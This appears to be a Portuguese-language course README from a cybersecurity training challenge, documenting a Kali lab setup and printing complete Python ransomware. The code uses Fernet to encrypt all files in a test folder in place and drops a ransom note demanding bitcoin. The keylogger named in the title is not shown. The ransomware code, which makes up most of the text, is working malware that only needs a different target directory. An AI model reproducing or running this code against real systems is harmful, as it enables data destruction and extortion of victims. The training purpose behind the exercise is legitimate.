# Curso-Santander-Ciber-seguran-a-do-zero-a-pratica-DIO-Desafio-Keylogger-e-Ransomware
Criando ambiente, implementando keylogger e Ransomware detectar, mitigar e nos proteger dos mesmos.
# Com as maquinas instaladas na maquinas virtuais.
# Na maquina kali, baixado visual Studio code e instalado.
Criado a pasta "malware" na maquina kali com o visual studio code
Criado a pasta Test_files dentro da pasta Malware com o visual studio code.
Criado o documento "senhas.txt" com o visual studio dentro da pasta malware com as informações "senha1: DIO_2025@hackers!#"
Criado o documento "dados_confidenciais" com o visual studio dentro da pasta malware com as informaçções "José Antonio
Vieira Filho
Cibersegurança Santander DIO_2026
"
No kali com o visual studio code aberto criado um novo arquivo na pasta "malware" com o nome "ransowmare.py",salvando o arquivo e inserindo dentro do mesmo a biblioteca de criptografia .
Inserido o codigo no terminal do visual studio code do arquivo "ransomware.py"
Codigo do ransomware 
"
from cryptography.fernet import Fernet
import os

# 1. Gerar uma chave criptográfica e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

# 2. Carregar a chave salva
def carregar_chave():
    with open("chave.key", "rb") as chave_file:
        return chave_file.read()

# 3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

# 4. Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransomware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

# 5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envie 1 bitcoin para o endereço x e envie o comprovante!\n")
        f.write("Depois disso, enviaremos a chave para você recuperar seus dados!\n")

# 6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransomware executado! Arquivos criptografados!")

if __name__ == "__main__":
    main()
"

      ao rodar o comando " python3 ransomware.py"
 no terminal do visual studio code os arquivos foram criptografados.
